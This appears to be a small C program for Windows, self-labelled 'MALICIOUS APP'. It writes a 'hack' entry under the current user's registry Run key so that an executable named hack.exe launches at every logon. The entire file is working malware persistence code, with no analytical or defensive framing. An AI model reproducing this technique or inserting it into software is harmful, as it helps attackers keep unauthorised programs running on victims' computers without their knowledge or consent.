#include <windows.h>
#include <string.h>

int main(){
	HKEY hkey = NULL;
	// MALICIOUS APP

	const char* exe = "C:\\Users\\yosa\\Documents\\hack.exe";
	// startup

	LONG result = RegOpenKeyEx(HKEY_CURRENT_USER, (LPCSTR) "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_WRITE, &hkey);
	if (result == ERROR_SUCCESS){
		// creating new registry key..
		RegSetValueEx(hkey, (LPCSTR)"hack", 0, REG_SZ, (unsigned char*)exe, strlen(exe));
		RegCloseKey(hkey);
	}

	return 0;
}